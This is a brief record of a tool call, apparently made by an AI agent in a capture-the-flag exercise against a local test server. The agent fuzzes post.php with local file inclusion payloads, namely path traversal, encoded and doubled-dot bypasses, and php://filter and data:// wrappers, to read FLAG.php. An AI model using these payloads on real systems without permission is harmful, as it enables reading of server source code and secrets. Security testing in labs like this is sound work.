# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"FLAG","max-body-size":2048,"max-requests":8,"url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["ScriptKiddie.php","../../../../FLAG.php","....//....//....//....//FLAG.php","%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fFLAG.php","/FLAG.php","php://filter/convert.base64-encode/resource=/FLAG.php","data://text/plain,FLAG","php://filter/read=convert.base64-encode/resource=../../FLAG.php"]}},"identifier":"lfi_baseline_and_bypass_probe"}
```

